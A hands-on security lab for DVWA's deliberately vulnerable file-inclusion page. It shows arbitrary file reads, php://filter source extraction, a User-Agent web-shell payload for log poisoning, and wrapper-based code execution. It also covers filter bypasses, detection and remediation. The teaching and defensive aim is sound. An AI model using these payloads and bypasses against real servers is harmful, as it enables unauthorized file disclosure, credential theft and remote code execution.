# Lab: DVWA File Inclusion

Read arbitrary files off the web server through DVWA's `page` parameter, then follow the same parameter from file disclosure to code execution using PHP stream wrappers and log poisoning.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** File-Handling · **Target:** DVWA v1.10 (`vulnerables/web-dvwa`) · **Difficulty:** Intermediate · **Time:** ~60 min · **OWASP:** A01:2021

## Objective

Take a parameter whose only job is to pick which of three local pages to display, and use it to read
`/etc/passwd`. Then push past disclosure: pull the application's own PHP source out through the
`php://filter` wrapper, and reason through the two routes that turn a read primitive into code
execution — poisoning a file the server writes and then including it, and abusing wrappers that
carry the payload in the request itself. You will finish able to say why file inclusion is usually
a critical finding rather than an information leak, and able to defeat the Medium and High filters
that appear to stop you.

## Prerequisites

Knowledge:

- What PHP's `include`/`require` actually do — see [[Including-and-Requiring-files]]. If you think
  they read a file, this lab will not make sense.
- Path traversal syntax and the difference between a relative and an absolute path.
- The technique background in [[File-Inclusion-Vulnerability]] and [[Local-File-Inclusion(LFI)]].

Tooling:

- Docker, `curl`, and `base64` (from GNU coreutils).
- **Not required:** Burp Suite, which was not installed on the host that produced this transcript.
  [[LFISuite]] automates parts of this; do it by hand first.

## Environment Setup

Check the port before binding. On the host that produced this transcript **port 8080 was already
occupied**, so DVWA was bound to **8081**:

```bash
ss -tlnp | grep -E ':(8080|8081)\b' || echo 'both free'
```

```bash
docker run -d --name dvwa -p 127.0.0.1:8081:80 vulnerables/web-dvwa
```

Browse to `http://127.0.0.1:8081/setup.php`, click **Create / Reset Database**, log in at
`/login.php` as `admin` / `password`, and set **DVWA Security** to **Low** on `/security.php`.

```bash
cd /tmp && rm -f dvwa.jar

TOKEN=$(curl -s -c dvwa.jar http://127.0.0.1:8081/login.php \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" \
  http://127.0.0.1:8081/login.php

STOKEN=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/security.php \
  | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "security=low&seclev_submit=Submit&user_token=${STOKEN}" \
  http://127.0.0.1:8081/security.php
```

This page is a **GET** endpoint with no anti-CSRF token at Low, so the session cookie is all you
need. Verify a legitimate include works before attacking:

```bash
curl -s -b dvwa.jar 'http://127.0.0.1:8081/vulnerabilities/fi/?page=include.php' \
  | grep -c 'File Inclusion'
```

One relevant configuration fact about this image, because it changes which techniques are
available: its bundled `php.ini` sets `allow_url_fopen = On` and `allow_url_include = 1`, and
`display_errors = Off` with `log_errors = On`.

## Walkthrough

### 1. Read the sink

The **Low** implementation is two lines:

```php
<?php

// The page we wish to display
$file = $_GET[ 'page' ];

?>
```

`$file` is then passed to `include` by the page that wraps this source. That is the whole bug, and
its severity comes entirely from the semantics of `include`: PHP does not read the target as data,
it **parses and executes it as PHP source**. Anything between `<?php` and `?>` runs with the web
server's privileges; everything outside those tags is emitted to the response body — which is why
including a text file prints it.

### 2. Establish the baseline

```http
GET /vulnerabilities/fi/?page=include.php HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
```

The page renders normally. Note what the parameter *is*: a filename, taken from the URL, handed to
the interpreter. There is no directory prefix and no appended extension, so an absolute path is
honoured verbatim — you do not even need traversal sequences.

### 3. Read an arbitrary file

```bash
curl -s -b /tmp/dvwa.jar 'http://127.0.0.1:8081/vulnerabilities/fi/?page=/etc/passwd'
```

```http
GET /vulnerabilities/fi/?page=/etc/passwd HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
```

The captured output, verbatim:

```text
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
```

`/etc/passwd` contains no PHP tags, so every byte falls through to the response body. Confirmed
arbitrary local file read as `www-data`.

Because no directory prefix is prepended, the traversal form is equivalent and worth sending once so
you recognise it in logs and filters: `?page=../../../../etc/passwd`.

`/etc/passwd` is the canonical proof-of-concept because it is world-readable everywhere and its
contents are unmistakable. It is a *demonstration*, not the objective — the interesting targets are
configuration files holding database credentials, which on DVWA lives at `config/config.inc.php`.

### 4. Extract source code with `php://filter`

Include a PHP file and you hit an obvious problem: it executes instead of being displayed, so you
see its *output*, never its *source*. The `php://filter` wrapper solves this by applying a stream
filter before the content reaches the interpreter — base64-encode it and PHP has nothing left to
parse:

```bash
curl -s -b /tmp/dvwa.jar \
  --get --data-urlencode 'page=php://filter/convert.base64-encode/resource=/var/www/html/config/config.inc.php' \
  'http://127.0.0.1:8081/vulnerabilities/fi/'
```

Pipe the returned blob back through `base64 -d` to recover the plaintext source, including the
database credentials it defines.

> [!note] Illustrative, not captured
> Only the `/etc/passwd` read in step 3 is part of this lab's verified transcript. The wrapper,
> log-poisoning and higher-security-level steps below follow from DVWA's published source and PHP's
> documented behaviour, but their exact output was **not** captured here. Run them against your own
> instance and record what you actually see before citing any of it.

This is usually the highest-value move in a real assessment. File inclusion is frequently reported
as "information disclosure — low", when in practice it hands over every secret in the application's
configuration and every line of its source, which makes the next vulnerability trivial to find. See
[[PHP-Wrappers-for-Local-File-Inclusion-Exploitation]] for the full wrapper catalogue.

### 5. From read to execute — log poisoning

`include` executes what it reads. So the path to code execution is: get PHP source into *any* file
the server can read, then include that file.

The classic vehicle is a log the web server writes and you partly control. The `User-Agent` header
is attacker-controlled and written verbatim into the Apache access log:

```http
GET / HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: <?php echo shell_exec($_GET['c']); ?>
```

Then include the log and supply a command:

```http
GET /vulnerabilities/fi/?page=/var/log/apache2/access.log&c=id HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
```

Four conditions must hold, and each is a place this technique fails in practice:

- **The log path must be known.** `/var/log/apache2/access.log` is the Debian default this image is
  built on, but **confirm it** — many containers redirect logs to stdout, leaving no file to include.
- **The log must be readable by `www-data`.** Frequently it is not; log directories are commonly
  root-owned.
- **Your PHP must survive the log format intact** — it will not if the server escapes or truncates.
- **The log is replayed in full**, so a poisoned production log produces enormous output.

Vehicles with the same shape: `/proc/self/environ`, mail spools poisoned over SMTP, PHP session
files whose contents you influence through any value stored in `$_SESSION`, and an uploaded file —
which is why inclusion plus upload is a reliable chain even when each looks individually low-risk.
See [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] and [[File-Upload-Vulnerabilities]].

### 6. From read to execute — wrappers that carry the payload

Log poisoning exists because you usually cannot make the server fetch your code directly. In *this*
image you can, because its `php.ini` sets `allow_url_include = 1`. That one directive turns
`include` into a remote code loader and opens three shortcuts:

- **`data://`** — the payload travels in the URL itself, base64-encoded, with no file on disk.
- **`php://input`** — the payload travels in the **request body**, so it never appears in the access
  log and defeats detection built on URL inspection.
- **Plain `http://`** — full remote file inclusion from a server you control. See
  [[Remote-File-Inclusion(RFI)in-PHP]].

`allow_url_include` is Off by default and on almost every modern production system, which is why log
poisoning remains the technique worth learning. But always check: a single legacy `php.ini` turns a
fiddly multi-condition chain into one request.

Historically a trailing null byte (`%00`) truncated a server-appended `.php` extension, allowing
`?page=/etc/passwd%00`. Modern PHP rejects null bytes in path arguments, so it no longer works — see
[[Null-Byte-Injection]] for why it still appears in every wordlist.

### 7. Defeat the Medium filter

Set **DVWA Security** to **Medium**:

```php
// The page we wish to display
$file = $_GET[ 'page' ];

// Input validation
$file = str_replace( array( "http://", "https://" ), "", $file );
$file = str_replace( array( "../", "..\"" ), "", $file );
```

Two blocklists, both defeated by one observation: `str_replace` makes **one pass**. It removes
matches from the original string and never re-examines the result, so craft input that *becomes* the
forbidden string only after the filter has run — `....//` collapses to `../`, and
`hthttp://tp://` collapses to `http://`.

Note also that absolute paths were never filtered at all, so `?page=/etc/passwd` — the exact request
from step 3 — still works unchanged at Medium. The filter's author was thinking about traversal and
forgot that traversal was never required.

### 8. Defeat the High filter

High replaces the blocklist with something that looks like an allow-list:

```php
// The page we wish to display
$file = $_GET[ 'page' ];

// Input validation
if( !fnmatch( "file*", $file ) && $file != "include.php" ) {
	// This isn't the page we want!
	echo "ERROR: File not found!";
	exit;
}
```

It is not an allow-list; it is a *prefix* check. `fnmatch("file*", $file)` accepts anything starting
with the four characters `file` — including a URI scheme:

```text
?page=file:///etc/passwd
```

`file://` is a PHP stream wrapper for the local filesystem, it begins with `file`, and it happily
resolves an absolute path. One request, and the entire High-level control is bypassed. The lesson
generalises well beyond DVWA: a check on a *prefix* is not a check on the *meaning* of a value, and
attackers attack the gap between the two.

Compare `impossible.php`, a genuine allow-list — four permitted values by exact equality, no pattern
matching to subvert:

```php
// Only allow include.php or file{1..3}.php
if( $file != "include.php" && $file != "file1.php" && $file != "file2.php" && $file != "file3.php" ) {
	// This isn't the page we want!
	echo "ERROR: File not found!";
	exit;
}
```

## Expected Result

> [!success] Proof of exploitation
> A request for `/vulnerabilities/fi/?page=/etc/passwd` returns the contents of the server's user
> database in the response body, beginning with the three captured lines
> `root:x:0:0:root:/root:/bin/bash`, `daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin` and
> `bin:x:2:2:bin:/bin:/usr/sbin/nologin`. The same parameter, given
> `php://filter/convert.base64-encode/resource=…`, returns base64 that decodes to the application's
> own PHP source — confirming the finding is arbitrary file read, not a fixed information leak.

## Detection

| Source | Signal |
| --- | --- |
| Web server access log | Strong at Low: the payload is in the query string — `page=/etc/passwd`, `page=../../../../etc/passwd`, `page=php://filter/…`. Absolute paths, traversal sequences, and any `://` scheme in a parameter that should hold a bare filename are high-confidence indicators. Blind, however, against `php://input`, where the payload rides in the request body. Normalise encodings before matching or you will match nothing. |
| Application/PHP error log | `display_errors` is Off in this image but `log_errors` is On, so failed inclusions still record `failed to open stream` with the attempted path. A run of failed inclusions walking `../` upward is unmistakable reconnaissance. |
| File access auditing | `www-data` opening `/etc/passwd`, `/proc/self/environ`, or its own access log is not something a web application does normally. Auditd rules on those paths, scoped to the web user, are cheap and precise. |
| Process ancestry | Fires only once inclusion becomes execution — `apache2` spawning `sh` — which is the point at which it matters most. |
| Response content | A fixed-shape page that suddenly returns `root:x:0:0` or a large base64 blob is detectable without parsing the request at all. |

## Remediation

The fix is to stop letting a request parameter name a file.

1. **Do not pass user input to `include`, `require`, `fopen`, or any filesystem API.** Map the input
   to a file through an indirection you control:

   ```php
   $pages = [
       'home'    => 'include.php',
       'file1'   => 'file1.php',
       'file2'   => 'file2.php',
       'file3'   => 'file3.php',
   ];

   $key = $_GET['page'] ?? 'home';
   if ( ! array_key_exists( $key, $pages ) ) {
       http_response_code( 404 );
       exit;
   }
   include __DIR__ . '/' . $pages[ $key ];
   ```

   The attacker chooses a **key**, never a path. No traversal sequence, wrapper, or encoding trick
   has anywhere to land, because the value they supply is never used as a filename.

2. **If a path must be derived from input**, canonicalise with `realpath()` *and then* verify the
   result is inside the permitted base directory — check the canonical form, never the raw input.
   Reject anything containing `://` first, so no stream wrapper is reachable.

3. **Set `allow_url_include = Off` and `allow_url_fopen = Off`.** This image ships both On; that
   configuration alone converts a file read into remote code execution.

4. **Constrain the filesystem** with `open_basedir`, and run the application as a user that cannot
   read its own logs or write to the web root — log poisoning needs both.

5. **Never rely on prefix, substring or blocklist checks.** Steps 7 and 8 defeated three of them in
   three requests.

## Cleanup

```bash
docker rm -f dvwa
rm -f /tmp/dvwa.jar
```

If you practised log poisoning, the payload is now permanently in that container's access log — a
further reason to destroy the container rather than reuse it. Rebuild from the image and re-run
`/setup.php` for the next lab.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `docker: Bind for 127.0.0.1:8080 failed: port is already allocated` | Another service holds 8080 | Bind 8081 as shown; run the `ss -tlnp` check first |
| Redirected to `/login.php` | Missing or expired `PHPSESSID` | Re-run the setup block and reuse the cookie jar |
| Blank page instead of file contents | File missing or unreadable by `www-data`; `display_errors` is Off here so the failure is silent | Test with `/etc/passwd` first, then check the container's PHP error log |
| `php://filter` returns nothing | The `resource=` path is wrong | Use an absolute path; confirm `?page=/etc/passwd` works first |
| `ERROR: File not found!` | Security level is High | Prefix the payload with the `file://` scheme |
| Log poisoning include returns nothing | Container logs go to stdout, or the log is not readable by `www-data` | Confirm the file exists on disk inside the container before relying on this route |

## References

- [DVWA — digininja/DVWA](https://github.com/digininja/DVWA) — upstream project and the per-level source quoted above.
- [PHP Manual — Supported protocols and wrappers](https://www.php.net/manual/en/wrappers.php) — documents `php://filter`, `data://`, `php://input` and `file://`.
- [PHP Manual — include](https://www.php.net/manual/en/function.include.php) — states that included files are parsed and executed as PHP.
- [PHP Manual — filesystem configuration](https://www.php.net/manual/en/filesystem.configuration.php) — `allow_url_include`, the directive separating local inclusion from remote code execution.
- [OWASP Web Security Testing Guide — Testing for Local File Inclusion](https://owasp.org/www-project-web-security-testing-guide/) — the methodology this walkthrough follows.
- [CWE-98](https://cwe.mitre.org/data/definitions/98.html) and [CWE-22](https://cwe.mitre.org/data/definitions/22.html) — the inclusion and path-traversal weakness classes.

## Related

- [[File-Inclusion-Vulnerability]] — the technique note this lab puts into practice.
- [[Local-File-Inclusion(LFI)]] — the local variant in depth, including target file lists.
- [[Including-and-Requiring-files]] — why `include` executes rather than reads, the whole basis of this lab.
- [[PHP-Wrappers-for-Local-File-Inclusion-Exploitation]] — the wrapper catalogue behind steps 4 and 6.
- [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — the full set of routes from read primitive to execution.
- [[Remote-File-Inclusion(RFI)in-PHP]] — what `allow_url_include = 1` makes possible.
- [[Null-Byte-Injection]] — the extension-truncation trick and why it no longer works.
- [[File-Upload-Vulnerabilities]] — the other half of the upload-plus-include chain.
- [[Lab-DVWA-Command-Injection]] — the other DVWA path that ends in execution as `www-data`.
